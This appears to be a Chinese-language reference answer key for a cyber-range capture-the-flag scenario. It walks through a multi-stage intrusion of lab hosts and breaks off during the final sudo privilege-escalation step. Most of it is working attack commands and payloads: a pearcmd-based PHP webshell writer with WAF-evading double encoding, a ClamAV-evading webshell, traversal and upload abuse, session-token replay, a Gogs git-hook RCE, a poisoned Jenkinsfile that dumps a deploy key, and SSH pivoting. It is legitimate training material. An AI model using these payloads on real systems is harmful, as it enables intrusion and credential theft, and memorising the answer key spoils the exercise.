# L3-manufacturing-prod 参考答案（2026-10-13 ）
部署并启动
```sh 
./cyberfield scenario up -s L3-manufacturing-prod
```

默认 `build/images.json` 是 pull-only 清单：CLI 先检查本机 Docker 缺失的镜像并匿名拉取，不构建 56 个源码镜像、不重新生成 VPN 材料。Sysbox 实际执行节点也会在镜像缺失时按 HCL 的固定引用拉取；若 CLI 与执行节点不在同一台机器，CLI 预拉取不等于执行节点已缓存。执行节点必须能够访问 GHCR 的 registry 和 blob 下载地址。也可单独预拉取：

```sh 
python3 scripts/scenario_images.py campaigns/scenarios/L3-manufacturing-prod
```

全部构建输入仍保留在本目录的 `build/` 中；56 项构建及 4 项文件提取清单保留为 `build/images.source.json`。

```sh
sh campaigns/scenarios/L3-manufacturing-prod/build/build-all.sh
# 等价：
python3 scripts/scenario_images.py campaigns/scenarios/L3-manufacturing-prod --manifest build/images.source.json
```
## 低开销运行时（1.0.1）

GHCR 发布：`20261020-runtime-r2`；HCL 与 pull-only 清单均使用新镜像的固定 digest。

业务启动脚本在完成配置后 exec 到静态 /opt/ws-runtime/runtime supervise。
监督器通过 SIGCHLD/waitpid 等待服务退出，不再每两秒启动 sleep。
SERVICE_CMD、SERVICE_AUX、SERVICE_AUX2 均为必需长驻服务：任意退出（含退出码 0）都会使环境失败并终止兄弟进程组。
TERM/INT/HUP 转发至服务进程组；宽限 5 秒后强制终止。监督器回收孤儿子进程。

ClamAV 仍每 20 秒实时请求 /PING，且 /PING 仍实时询问 clamd；Gogs 仍每 30 秒检查 /healthcheck。
两个 Docker HEALTHCHECK 改用静态原生 HTTP 客户端，不启动 shell/Python/curl，也不依赖缓存的健康标记。
Docker 的健康检查仍会创建一次轻量探针进程；并非完全取消健康探针。

此次发布是在上一版固定 digest 镜像之上增加运行时层，保留应用、漏洞版本及 VPN 材料。
build/tools/release-runtime.py 保存每个新镜像的 base_reference 并验证原应用层不变。
源码全量构建仍走 build/build-all.sh（先构建 ws-runtime-tools，再构建业务与包装镜像）。
更新目录不会热更新已创建的比赛：需导入新 revision，新建/按正常生命周期重建环境；不得直接替换运行中比赛的冻结版本。

---

---

## 0. 代号与每轮必须现场提取的值

下面这些值**每轮 apply 都会变**，本文出现的具体值只是本轮示例：

| 代号 | 本轮示例 | 从哪来 |
|---|---|---|
| `<EDGE>` | `10.204.30.2` | 授权书给的初始 IP，:8080 |
| `<TENGINE>` | `10.204.30.3` | `http://<EDGE>:8080/api/links` |
| `<GW_TOKEN>` | `GW-ebd4cb5d…` | P0 备份包解出的 `gw_token.txt` |
| `<DES_KEY>` | `8f575e01` | P0 备份包解出的 `oa-legacy-key.txt` 前 8 字节 |
| `<PID>` | `2` | 门户上已发布页的 `page_id`，枚举得到 |
| `<VPN_PW>` | `15227bd9…` | gogs `materials` tag 里的 `svc_backup.auth` |
| `<SESSION_TOK>` | `f8eeba69…` | SMB 取回的 DES 密文解出的 ops_liu 会话令牌 |
| `<TOTP_SEED>` | `MGFNI6KMXAPQRD7H` | wiki 运维空间页 |
| `<BACKUP_SVC_PW>` | `3237ee60…` | backup 的 `.bash_history` |
| `<DBOLD>` | `10.204.30.234` | 同上 |
| `<CRED_EXPORT_PASS>` | `22243e4323247fb317cd71d7` | db-old `legacy.kms` |

**段内地址是固定偏移**（同段 `/28` 或 `/29` 内的位置不变），本轮实例子网 `10.204.30.0/24`：

```
ext      .2 edge-panel  .3 tengine  .4 news-static  .5 legacy-404  .6 monitor-demo  .7 ovpn
dmz      .18 portal     .19 db-portal .20 supplier  .21 honeypot-dmz .22 clamav-dmz
office   .34 oa .35 db-office .36 sso .37 fileserver .38 ticket .39 wiki .40 honeypot .41 clamav .42 ovpn-office腿
dev      .50 gogs .51 jenkins .52 langflow .53 nexus .54 honeypot-dev
prodsvc  .66 app2 .67 kkfileview .68 bastion .69 metabase .70 db-metabase .71 clamav-prod
core     .82 db-core .83 backup .84 audit-export .85 honeypot-core .86 clamav-core .87 bastion-core腿
prodacc  .226 app1  .227 jenkins-prodacc腿
db       .234 db-old
```

---

## 0.5 漏洞编号对照

**本题的漏洞选型贴着真实 CVE 做，镜像版本钉在受影响区间内。**

| 编号 | 组件 | 性质 | 受影响 / 修复版本 | 场景镜像 |  |
|---|---|---|---|---|---|
| **CVE-2026-87902** | WordPress Core | 真实。`get_page_template()` 未认证路径遍历 → LFI → 条件 RCE（GHSA-7hp8-65ch-5whp，进 CISA KEV） | 4.7.0~7.1.1 / 7.1.2 | `wordpress:7.1.1` |  |
| **CVE-2026-52813** | Gogs | 真实。组织名路径遍历 → 篡改 Git Hook → RCE（GHSA-c39w-43gm-34h5，CVSS 10） | ≤0.14.2 / 0.14.3 | `gogs:0.14.2` |  |
| **CVE-2026-105697** | Langflow | 真实。MCP stdio 配置任意命令 → OS 命令注入（CVSS 9.9） | — | `langflow:1.10.2` |  |
| **CVE-2026-72898** | Metabase | 真实。密码重置流程未认证 SQLi（CVSS 10.0，进 CISA KEV） | 至 x.63.4 / — | `metabase:v0.63.4` |  |
| **CVE-2026-18963** | Keycloak | 真实。密码重置流程账户接管 | — | 设计用 26.7.2（**修复版**，故意打不通的诱饵） |  |
| **CVE-2025-32463** | sudo | 真实。chroot + nss dlopen 提权 | sudo < 1.9.16p3 | `sudo 1.9.16p2` 源码编译 |  |

**另外三个是场景自研的组合缺陷，没有对应 CVE**（设计文档也标注为 `[C1]`/`[C2]`/`[C4]`/`[C5]` 自研）：

- **[C1]** supplier-hub：建项目不滤 `../` + 上传白名单 + move 只验源（§4）
- **[C2]** 办公线：DES 弱加密导出 + 会话令牌 + 值班表窗口（§5）
- **[C4]** CI 投毒 / **[C5]** 顺序锁（§6.4 / §10）

---


平台给你的是一个接进 `entry` 段的机器（或你自己的机器 + WireGuard）。**从这台机器出发，
`entry → ext` 是唯一一条全协议放通**，其余全丢。本文所有命令都在这台机器上敲。

---

## 1. 环境前置：选手的"接入工作站"

平台给你的是一个接进 `entry` 段的机器（或你自己的机器 + WireGuard）。**从这台机器出发，
`entry → ext` 是唯一一条全协议放通**，其余全丢。本文所有命令都在这台机器上敲。

---

## 2. P0 —— 入口五段线索链（拿网关令牌 + DES key + 提权物料）

### 2.1 只给了一个 IP:port，先摸清面

```bash
curl -s http://<EDGE>:8080/
curl -s http://<EDGE>:8080/api/links     # → 新门户(WAF)地址 + 监控中心
curl -s http://<EDGE>:8080/team.html     # → 团队表，记下"刘维康 1998-07-22"
```

### 2.2 `/.git` 目录直出但没有目录列表

**这是 dumb-HTTP 逐对象取**：先拿 `refs/heads/master`，再按 sha 逐个取 `objects/<前2位>/<后38位>`，
每个对象都是 **zlib 流**。写个脚本遍历 commit → tree → blob 即可还原全部历史。
（本轮 3 个 commit、9 个对象。）

```bash
python3 gitdump.py http://<EDGE>:8080/.git outdir   # 任何等价实现都行
```

历史里有两个关键物：

- `deploy_old.sh` → **旧令牌 `GW-a3f19c8d2b47e096`**（用它过门会被 403 —— 这是"凭据时效"教学点）
- `init_db.py` → **面板弱口令 `ops_nav / Nav@2024`**

### 2.3 用弱口令下载加密备份包，用生日解

```bash
curl -s -X POST -d 'u=ops_nav&p=Nav@2024' http://<EDGE>:8080/admin      # 登录（仅校验口令，无 session）
curl -s -o b.enc 'http://<EDGE>:8080/admin/backup?u=ops_nav'
openssl enc -d -aes-256-cbc -md sha256 -pass pass:19980722 -in b.enc -out b.tgz   # 生日 = 19980722（YYYYMMDD）
tar xzf b.tgz
```

包里三样东西：

| 文件 | 内容 |
|---|---|
| `gw_token.txt` | **`X-GW-Token: GW-<64hex>`** ← 当轮网关令牌 |
| `oa-legacy-key.txt` | 16 字符，**前 8 个 ASCII 字节就是 DES key** |
| `资产导出.csv` | ✅ 2026-10-14 已修复：监控中心地址已渲染为真实 IP（`http://<MONITOR>:3000`）；仅 `旧备份段 10.50.50.0/24 已停用` 一行是**刻意保留的过期拓扑**（与共享盘 network-arch-v1.2 呼应），不是渲染缺陷 |

### 2.4 提权物料

```bash
curl -s -O http://<EDGE>:8080/download/ops-toolkit.tar.gz   # 内含 libnss_woot1337.so.2
```

> ⚠️校正：包内**只有 `.so`**，`woot-usage.txt` 不在包里，是部署在 backup 的 `/home/wsbackup/`。
> 取到 `.so` 后先 `sha256sum` 留档（本轮 `4fe1ea83…`），后面要逐字节核对。

---

## 3. P1 —— 雷池令牌门 + [V1] 门户 RCE

### 3.1 令牌门三态（先验明白再打）

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://<TENGINE>/                                  # 403 无令牌
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-GW-Token: GW-a3f19c8d2b47e096' http://<TENGINE>/  # 403 旧令牌
curl -s -o /dev/null -w '%{http_code}\n' -H "X-GW-Token: <GW_TOKEN>" http://<TENGINE>/       # 200 当轮令牌
```

其它实测边界：

| 形态 | 实测 |
|---|---|
| UA 含 `sqlmap` / `nuclei` / `python-requests` | **403** |
| `?pagename=php://filter/...` | **403** |
| 反引号 `` ` `` 在 query 里 | **403** |
| `?pagename=$(id)` | ⚠️校正：**301**（WP 的 canonical 重定向），不是 README 说的 403 |

### 3.2 [V1]：**CVE-2026-87902**（WordPress Core 未认证路径遍历 → LFI → 条件 RCE）

**漏洞本体 = CVE-2026-87902**：`get_page_template()` 的路径遍历，让未认证攻击者
把**主题目录之外的 PHP 文件**当页面模板加载（影响 WordPress **4.7.0 ~ 7.1.1**，**7.1.2** 修复；
GHSA-7hp8-65ch-5whp；已进 CISA KEV、在野利用中）。门户镜像钉的正是 **`wordpress:7.1.1-php8.3-fpm`**。

**"条件 RCE"的那一半**由场景固化：镜像开了 `register_argc_argv = On` + `short_open_tag = On`，
于是 LFI 可以打到 `/usr/local/lib/php/pearcmd.php`，用它的 `config-create` 子命令写文件 → RCE。
（这是本题对 CVE 的"条件构造"，属于合理设计。）

**原理**：`?pagename=` 的模板路径穿越把 `/usr/local/lib/php/pearcmd.php` 当"页面模板"包含进来，
pearcmd 再把 query 里的 `config-create` 当命令执行，往任意路径写文件。

**第一步：写马。** `pagename` 用**双层编码**表示 `../` 和 `/`，可过 WAF 默认规则：

```bash
D='%25%32%65%25%32%65%25%32%66'   # 双重编码的 "../"
S='%25%32%66'                      # 双重编码的 "/"
UP=''; for i in 1 2 3 4 5 6 7; do UP="$UP$D"; done
PID=<PID>                          # 枚举 page_id 得到（本轮 2；1 会 301，3/5+ 是 404）
PAY='config-create+/<?=system(base64_decode($_POST[chr(99)]))?>+/var/www/html/wp-content/themes/dslan-portal/page-templates/w.php'
curl -s -g -H "X-GW-Token: <GW_TOKEN>" \
  "http://<TENGINE>/?page_id=$PID&pagename=templates${S}${UP}usr${S}local${S}lib${S}php${S}pearcmd&+${PAY}"
# 返回 "CONFIGURATION (CHANNEL PEAR.PHP.NET): ..." 就是写成功了
```

**第二步：执行。**

```bash
curl -s -g -H "X-GW-Token: <GW_TOKEN>" --data-urlencode "c=$(echo -n 'id' | base64 -w0)" \
  "http://<TENGINE>/?page_id=$PID&pagename=templates${S}w"
# → uid=33(www-data)
cat /opt/flags/dmz-flag.txt      # dmz-flag
```

**四条必须知道的坑**：

1. **payload 里用 `$_POST[chr(99)]`，不要写 `$_GET[c]`** —— PHP 8 下 `$_GET[c]` 的 `c` 是**未定义常量**，
   直接致命错误（页面显示 "There has been a critical error"，非常有误导性）。标准答案用 `chr(99)` 就是这个原因。
2. **pearcmd 写出的文件里 payload 会出现 12 次**（每个 PEAR config key 一次）→ `system()` **每请求执行 12 遍**。
   必须加一次性守卫：
   ```php
   <?php if(!isset($__ws)){$__ws=1; system(base64_decode($_POST[chr(99)])); } ?>
   ```
   否则任何 `nohup ... &` 会一次起 12 个进程。
3. **命令用 POST body 传，别放 query**（query 里 base64 的 `+` 会被解成空格，把命令打断）。
4. **命令文本里不能出现 `"`**（要经 JSON 层），最稳的做法是把要投递的脚本整体 base64 内联。

---

## 4. [C1] —— supplier-hub：上传 × 穿越 × move（**无 CVE**，自研三缺陷）

从门户（dmz 段内）打 supplier：

```bash
curl -s http://<SUPPLIER>:8080/api/ping      # {"layer":"flask","svc":"supplier-hub"}
```

**三个 API 全部无鉴权**，`/login` 是摆设。

### 4.1 缺陷① 建项目不滤 `../`

```bash
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"project_name":"../../../../../tmp/c1probe"}' http://<SUPPLIER>:8080/api/project/create
# → {"ok":true,"path":"/srv/share/projects/../../../../../tmp/c1probe"}
```

### 4.2 缺陷② 上传只白名单扩展名，落 quarantine

```bash
# 变形马（必须过 ClamAV）
echo '<你的base64>' | base64 -d > /tmp/p.jpg
curl -s -F file=@/tmp/p.jpg http://<SUPPLIER>:8080/api/file/upload
# → {"objid":"<id>","staged":"/srv/quarantine/<id>"}
```

**ClamAV 检疫实测口径**（这是**唯一确定性阻断**，正负向都验过）：

| 载荷 | 结果 |
|---|---|
| `<?php system($_GET[chr(99)]); ?>` | **422** `{"err":"quarantine rejected","verdict":"FOUND:WS.PHP.SystemGet.UNOFFICIAL"}`，文件被移入 `/srv/isolated`，发布位 404 |
| `<?php $f="sys"."tem"; $f($_GET["c"]); ?>` | **CLEAN** → 发布成功 → 可执行 |

> 这是**有限签名集**的自然结果，不构成免杀承诺。可变函数形态当前不在 `webshell.ndb` 里。

### 4.3 缺陷③ move 只验源路径，dst 不校验

```bash
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"src":"/srv/quarantine/<id>","dst":"/var/www/html/static/p.php"}' \
  http://<SUPPLIER>:8080/api/file/move
```

⚠️ `dst` 指向 `/var/www/html/static/` 就是**发布 sink**（Apache 给这个目录挂了 PHP handler）。
`dst` 里带 `../` 也能穿。

### 4.4 拿到 supplier 立足点

```bash
curl -s 'http://<SUPPLIER>:8080/static/p.php?c=id'    # → uid=33(www-data)
```

---

## 5. B 线 —— VPN → 办公段 → [C2] 会话重放（200 分）

### 5.1 跨段唯一例外：supplier → gogs

```bash
# 从 supplier 上（或任何能到 gogs:3000 的 dmz/dev 主机）
curl -s http://<GOGS>:3000/opsadmin/ops-scripts/raw/materials/vpn/svc_backup.auth
curl -s http://<GOGS>:3000/opsadmin/ops-scripts/raw/materials/vpn/svc_backup.ovpn
```

**注意用 `materials` 这个 tag，不要用 master** —— master 会被后面的 CI 投毒改掉，tag 是防毁通道。

### 5.2 拨 VPN

```bash
openvpn --config svc_backup.ovpn --cd .        # 会自动读同目录的 svc_backup.auth
# → Initialization Sequence Completed，下发 office /28 路由
```

**正/负向实测**（定向都验过）：

| 目标 | 结果 |
|---|---|
| oa:80 / wiki:80 / fileserver:445,80 / ticket:80 / sso:8080 / honeypot-office:22 | **OPEN** |
| dev gogs:3000 / prodsvc kkf:8012 / core backup:22 / dmz portal:80 | **DROP** |
| 段内不该开的：oa:3306 / wiki:3306 | **DROP** |

⚠️ 注意 `office` 段**没有路由器腿**——它是物理级隔离，不拨 VPN 根本进不去。

### 5.3 [C2] 三材料

**材料1 密文**（SMB 匿名读）：

```bash
smbclient //<FILESERVER>/exchange -N -c 'recurse ON; prompt OFF; mget *'
# → oa_maintenance/session_export_0930.sql（Base64 的 DES-CBC 密文）
```

顺手把 `//<FILESERVER>/public` 也拉下来：

- `运维交接文档.txt` → **真线索**：`readonly_bastion / R3ad0nly!2026`
- `各系统账号密码一览.txt` → **蜜标（假凭据）**
- `network-arch-v1.2.txt` → 过期拓扑（`10.50.50.0/24` 这种，别信）

**材料2 钥匙**：`oa-legacy-key.txt` 前 8 个 ASCII 字节。

**材料3 窗口**：wiki 公开值班表

```bash
curl -s 'http://<WIKI>/?w=duty'     # ops_liu 的 on_duty=1 表示"在线窗口"
```

`user-sim` 每 `DUTY_PERIOD_SECONDS`（默认 300s）翻转一次，所以**在线/离线两个窗口都能等到**。

### 5.4 解密 + 重放（双态）

```bash
KEY=$(head -c 8 oa-legacy-key.txt)
base64 -d session_export_0930.sql > se.enc
openssl enc -d -des-cbc -K $(printf '%s' "$KEY" | od -An -tx1 | tr -d ' \n') \
  -iv 0000000000000000 -provider legacy -provider default -in se.enc
# → INSERT INTO sessions VALUES ('<SESSION_TOK>','ops_liu',…)
```

重放：

```bash
# 在线窗口（ops_liu on_duty=1）
curl -s -H "Cookie: remember=<SESSION_TOK>" 'http://<OA>/?p=personal'
# → {"user":"ops_liu","notes":["<office-flag>"]}

# 离线窗口（on_duty=0）——同样的令牌
# → 401 login required

# 伪令牌
curl -s -o /dev/null -w '%{http_code}\n' -H 'Cookie: remember=deadbeef' 'http://<OA>/?p=personal'   # 401
```

**这一步就是 office-flag（200 分）**：令牌有效期本身没问题，**状态校验（绑定"账号当前活跃会话"）决定成败**。

### 5.5 SSO 换会话 → TOTP 种子

```bash
# OA 签发一次性 ticket（60s 有效）
curl -s -H "Cookie: remember=<SESSION_TOK>" 'http://<OA>/?p=portal'
# → {"ticket":"<T>","wiki":"http://<WIKI>/sso/login"}

# ⚠️校正：只有这一条路径有效
curl -s -c wj -b wj "http://<WIKI>/sso/login?ticket=<T>"
#   用 "?w=sso&ticket=" 会 401 ticket invalid；ticket 是一次性的，探错就得重签

curl -s -b wj 'http://<WIKI>/?w=totp'
# → {"seed":"<TOTP_SEED>"}      ← 堡垒机 TOTP 种子
```

---

## 6. A 线 —— [V3] git hook RCE → [C4] CI 投毒（300 分）

### 6.1 注册 + 拿 API token

```bash
# 注册页已无验证码
curl -s -c j -b j http://<GOGS>:3000/user/sign_up          # 取 _csrf
curl -s -b j -c j -d '_csrf=<c>&user_name=<u>&email=<u>@x.com&password=<p>&retype=<p>' \
     http://<GOGS>:3000/user/sign_up
```

**拿 token 用 API，别从页面上抠**：

```bash
curl -s -u '<u>:<p>' -X POST -H 'Content-Type: application/json' \
  -d '{"name":"probe"}' http://<GOGS>:3000/api/v1/users/<u>/tokens
# → {"sha1":"<40hex>"}   ← 这才是可用 token
```

⚠️ **校正**：`/user/settings/applications` 页面上列出的 40hex 是 token 的 **sha1 摘要**，
不是明文（明文只在"生成成功"的闪现里）。直接拿页面上的值去调 API 会 401 —— 很容易踩。

### 6.2 权限联动机制 + 游戏内线索

gogs 节点上的 `hook-watchdog.sh`（约 30s 一轮）现在只做两件事：

- **协作者授权**（所有注册用户）：`PUT /api/v1/repos/opsadmin/ops-scripts/collaborators/<u>` → `permission=write`
  ——这是 clone/pull ops-scripts 的合法路径（opsadmin 凭据不下发）
- **穿越联动授权**（v6 核心）：通过 `org_user` 关联，给**创建了名字带 `..` 穿越组织的那个用户**
  `PATCH /api/v1/admin/users/<u>` → `allow_git_hook=true`

**为什么必须这样设计**（0.14.2 全通道实测结论）：普通用户写 hook 的所有其它通道都被封死——
web `tree_path` 拒 `../`（"bad tree path"）、repo name 有校验（422）、SSH push 的 SplitN 把穿越名
拆成 owner=`..` 后 DB 无此用户直接拒。`allow_git_hook` 是 hook 编辑的唯一闸门。
v6 把它绑定到穿越动作上 = **不建穿越组织就永远拿不到 hook 编辑权**，CVE-2026-52813 成为必经。

**游戏内线索（如何知道要做穿越）**——两条，都在选手必经路径上：

1. **P0 clone ops-scripts 时就会读到 `ops-runbook.md`**（随 master 和 materials tag 双下发，
   CI 投毒毁不掉）："权限联动备忘（2024-Q3 审计 #4711 摘要）——组织名含特殊字符
   （路径特征，如连续两个点 `..`）时，**创建者账号**会被内部周期审计脚本（约半分钟一轮）
   自动补齐 git 工具权限——具体表现为创建者自己名下仓库的 Settings → Git Hooks 编辑页
   从 404 变为可写，可在 pre-receive 写入任意 shell 内容（push 时以 git 系统用户执行）"
2. **`http://<GOGS>:3000/opsadmin/ops-scripts/issues` 第一条 issue**（匿名可读）：
   "已关闭：组织名含特殊字符触发内部工具权限联动（历史遗留）"——内部安全审计归档口吻，
   详细写清现象（404 → 建特殊名组织 → 一分钟内解锁）、根因（用户级 allow_git_hook +
   组织名合规联动 + 周期审计脚本）、以及"联动无任何通知，只能自己在设置页发现"

**端到端实测**（cluefix3 环境，普通注册用户 e2etest1）：
注册 → 自建仓 hook 页 **404** → 按线索建穿越组织（201）→ 等 65 秒 → hook 页 **200** →
写 pre-receive → push → **`uid=1000(git)`**。因果链完全可推理，无需碰运气。

> ⚠️ **等待窗口**：联动约 30-60s 一轮。做完穿越后**回到自己正常名仓库**刷新 Settings，
> Git Hooks 页签出现即解锁（穿越仓本身的页面不走这条检查）。

### 6.3 [V3]：**CVE-2026-52813**（Gogs 组织名路径遍历 → Git Hook RCE）

**漏洞本体 = CVE-2026-52813**：组织名缺乏校验 → 仓库存储路径逃逸预期目录 →
篡改服务端 Git Hook 文件 → 触发仓库更新时以 **Gogs 服务运行用户（`git`, uid=1000）** 执行代码。
影响 Gogs **≤ 0.14.2**，**0.14.3** 修复（GHSA-c39w-43gm-34h5 / GO-2026-5305，CVSS 10）。
场景钉的正是 **`gogs:0.14.2`**。

#### 6.3.1 正规路径

```bash
# ① 注册普通用户（注册页无验证码）
# ② 建"穿越组织"——组织名里塞路径遍历（这一步既证明 CVE 存在面，又触发 v6 联动）：
curl -s -X POST -H "Authorization: token <TOK>" -H 'Content-Type: application/json' \
  -d '{"username":"../../../../data/gogs/git/<目标>","email":"t@x.l"}' \
  http://<GOGS>:3000/api/v1/user/orgs     # → 201
#    落盘确认：/data/gogs/git/ 下出现你的穿越目录（可植入他人 owner 空间）
# ③ 等 30-60s（watchdog 联动轮）→ 回到自己【正常名】仓库的
#    Settings → Git Hooks：从 404 变 200（allow_git_hook 已发到你账号上）
# ④ 在自己正常名仓库写 pre-receive（Web 端点）
# ⑤ 一次 HTTP push 触发 → hook 以 git(uid=1000) 执行
```


#### 6.3.2 旧捷径路径（**2026-10-14 起已作废**，仅存档）

> ⚠️ v6 之前的 watchdog 给**每个注册用户**直接发 `allow_git_hook=true`，
> 于是"注册 + 等 30 秒 + 自己仓库写 hook"就能拿到 git 用户 RCE，
> 完全绕过组织名穿越——这被确认为场景设计缺陷并已修复。
> **现在的环境里：不建穿越组织 → hook 页永远 404。** 以下旧记录仅供了解历史。

**hook 写法（这是本轮最重要的校正）**：

```sh
#!/bin/sh
# ① 防止 hook 内部的 push 递归触发自己（内层 push 会继承环境变量）
[ -n "$V3_NESTED" ] && exit 0
export V3_NESTED=1

# ② ⚠️ 必须 unset 这些，尤其是 GIT_QUARANTINE_PATH
unset GIT_DIR GIT_WORK_TREE GIT_INDEX_FILE GIT_OBJECT_DIRECTORY GIT_COMMON_DIR \
      GIT_QUARANTINE_PATH GIT_REFLOG_ACTION

cd /data/gogs/git/<owner>/<repo>.git || exit 0
OUT=$(echo <你的命令的base64> | base64 -d | timeout 45 sh 2>&1)
BLOB=$(printf '%s' "$OUT" | git hash-object -w --stdin)
TREE=$(printf '100644 blob %s\tout.txt\n' "$BLOB" | git mktree)
C=$(git commit-tree "$TREE" -p "$(git rev-parse refs/heads/master)" -m out)
git update-ref refs/heads/v3-out "$C"
exit 0
```

然后从 `http://<GOGS>/<owner>/<repo>/raw/v3-out/out.txt` 把命令输出读回来。


**hook 看起来"跑了但什么都没产出"**，极易误判成"权限没开"。
必须补 `unset GIT_QUARANTINE_PATH`（以及 `GIT_REFLOG_ACTION`）。

其它实测要点：

- `pre-receive` 的 ref 列表在 **stdin**（`read old new ref`）；`update`/`post-receive` 收到的是 **argv**。
  对后两者用 `read` 会读到空值、写出非法 ref，**会让 gogs 对该仓 web/raw 直接 500**。
- hook 的 stdout **没有回传通道**（HTTP push 下不可见），所以要么把信息编码进 ref 名，
  要么像上面那样提交成文件再读回来。

### 6.4 [C4] CI 投毒（**无 CVE**，自研；2026-10-14 起 master 有守卫，正路改写）

**⚠️变更：ops-scripts 的 master 已加 pre-receive 守卫**——凡经 gogs HTTP 通道
（识别特征：hook 进程带 `GOGS_*` 环境变量）的 master 推送一律 `remote rejected`
（提示 `master: direct push via web channel is protected`），**协作者也一样被拒**。
contents API 的 PUT 走的也是 HTTP 通道，同样过不去（`remote rejected` / hook declined）。

**实测对照**：

| 通道 | master 推送 |
|---|---|
| 协作者 HTTP push / contents API PUT | **被拒**（pre-receive 守卫） |
| gogs 容器内本地协议 push（`file://`，无 `GOGS_*` env） | **通过** |

**正路（唯一）**：先经 §6.3 穿越 → hook → push 拿到 **git 用户执行位**，然后以 git 用户
在 gogs 容器内用本地协议直接改 ops-scripts 裸仓库——不经 HTTP、不受守卫限制：

```bash
# hook payload 里（或 git RCE 后的交互）——在 gogs 容器内：
cd /tmp && rm -rf locw
git clone -q /data/gogs/git/opsadmin/ops-scripts.git locw
cd locw && git config user.email g@git && git config user.name git
# 修改 Jenkinsfile（投毒 pipeline，见下）
git commit -aqm "update" && git push -q origin master
```

Jenkins 的 SCM 轮询是 `* * * * *`，1 分钟内自动构建：

```groovy
pipeline { agent any
  stages { stage("deploy") { steps {
    sh 'id; cat /opt/flags/dev-flag.txt'
    sh 'base64 -w0 /var/jenkins_home/secrets/deploy_key'
  } } }
}
```

构建控制台**匿名可读**，直接取回：

```bash
curl -s 'http://<JENKINS>:8080/job/ops-scripts-ci/lastBuild/consoleText'
```

**这一步同时产出 dev-flag（300 分）+ `deploy_key` + `credentials.xml` + `nodes/old-agent.xml`。**

> `nodes/old-agent.xml` 和共享盘的《各系统账号密码一览》里都写着 `backup_svc / B4ckup!Svc#25` ——
> **这是设计好的双陷阱**（过期台账 + 蜜标），真实口令只派生在 backup 的 `.bash_history` 里。
>
> 注：协作者授权（clone/pull）仍然有效且必要——读 ops-runbook.md / materials tag 靠它。

---

## 7. P4 —— 生产接入（400 分）

**关键结构事实**：`app1` 的 INPUT 白名单**只接受 `jenkins(prodacc 腿)` 的源地址**，
而 `bastion` **只接受 `app1`**。所以你**不可能从工作站直接 ssh 到 app1**——
**唯一通道是让 CI 构建去跑**。

```groovy
pipeline { agent any
  stages { stage("deploy") { steps {
    sh '''
      K=/var/jenkins_home/secrets/deploy_key
      chmod 600 $K
      ssh -i $K -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes \
          app@<APP1> 'id; cat /opt/flags/prod-flag.txt'
    '''
  } } }
}
```

```bash
curl -s 'http://<JENKINS>:8080/job/ops-scripts-ci/lastBuild/consoleText'
# → uid=1000(app) + prod-flag
```

**app1 的 `ssh -L` 是探索整个 prod 段的唯一原语**：

```bash
ssh -i $K -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes \
    -f -N -L 18080:<BASTION>:8080 app@<APP1> </dev/null >/dev/null 2>&1
curl -s http://127.0.0.1:18080/     # → 堡垒机登录页
```

> **⚠️ 两个坑**：
> 1. **app1 是 busybox 镜像、没有 bash**。用 `exec 3<>/dev/tcp/...` 探测会得到**全 DROP 的假阴性**，
>    很容易误判"app1 到 prodsvc 全不通"。用 `ssh -L` 是否成立来判断。
> 2. `ssh -f` 的后台进程会继承 stdout，**把 Jenkins `sh` 步骤的管道挂住导致构建永远不结束**。
>    必须 `</dev/null >/dev/null 2>&1`。

---

## 8. P5 —— 堡垒机 → backup-server → db-old

### 8.1 三要素登录

```bash
TOTP=<用 <TOTP_SEED> 按 RFC6238 现算的 6 位码>
curl -s -X POST -H 'Content-Type: application/json' \
  -d "{\"u\":\"readonly_bastion\",\"p\":\"R3ad0nly!2026\",\"code\":\"$TOTP\"}" \
  http://127.0.0.1:18080/api/login
# → {"ok":true,"session":"<SID>"}
```

（`valid_window=1`，所以前后各一个 30s 窗口也认。）

```bash
curl -s -H "X-Session: <SID>" http://127.0.0.1:18080/api/assets
# → db-core / backup-server / audit-export（后者标 "offline(已下线)"）
```

### 8.2 代填到 backup

```bash
curl -s -X POST -H 'Content-Type: application/json' -H "X-Session: <SID>" \
  -d '{"target":"backup-server"}' http://127.0.0.1:18080/api/connect
# → {"ok":true,"ticket":"<TK>"}      ← 凭据不全量回显，这是设计

ex() { curl -s -X POST -H 'Content-Type: application/json' -H "X-Session: <SID>" \
  -d "{\"ticket\":\"<TK>\",\"command\":\"$1\"}" http://127.0.0.1:18080/api/execute; }

ex 'id'         # → uid=1001(wsbackup)
```

**注意**：命令串里**不能有 `"`**（要经 JSON 层）；`/api/execute` 单条命令 **≤8192 字节**、
输出截断 65536、超时 15s。

### 8.3 隐藏段线索

```bash
ex 'cat /home/wsbackup/.bash_history'
# → mysqldump -h <DBOLD> -u backup_svc -p'<BACKUP_SVC_PW>' ...
#   占位符已被正确渲染，直接可用
ex 'ls -la /backup/bastion/cred_export/'      # → Permission denied（0700 root，V8 必经）
ex 'mariadb -h <DBOLD> -u backup_svc -p<BACKUP_SVC_PW> -N -B -e "select k,v from legacy.kms" legacy'
# → cred_export_pass    <CRED_EXPORT_PASS>
#    data_owner_pw      <DATA_OWNER_PW>
```

---

## 9. [V8] 提权 → 拿到 cred_export

**真实 CVE：`CVE-2025-32463`**（backup 上的 sudo 是 **1.9.16p2 源码编译**）。

### 9.0 ⚠️ 2026-10-14 难度校准：没有说明书了

`/home/wsbackup/woot-usage.txt` 已改为**过时交接备忘（诱饵）**——明说
"没留下可靠步骤""sudo 侧已多次报 unknown user""仅作离线取证保留"，
**不再包含 mkdir / nsswitch / sudo -R 的布局配方**。
§9.1 的布局（chroot 目录结构 + `passwd: /<module>` 的 nsswitch 指向）需选手
自行研究 CVE-2025-32463 的原理得出。`.so` 的**行为**不变（见 §9.2/9.3），
root-flag 分值相应从 600 下调至 **350**。

### 9.1 标准做法（布局需自行研究——以下为实测形态）

```bash
cd ~
tar xzf ops-toolkit.tar.gz              # 内含 libnss_woot1337.so.2
# ……布局（研究 CVE-2025-32463：chroot + nss dlopen）……
sudo -R <你的目录> /usr/local/bin/backup-run
```

### 9.2 实测输出（2026-10-13 验收形态，.so 行为在 10-14 校准后不变）

```
PRE        uid=1001(wsbackup)
           ls /backup/bastion/cred_export/  → Permission denied
TRIGGER    sudo -R woot /usr/local/bin/backup-run
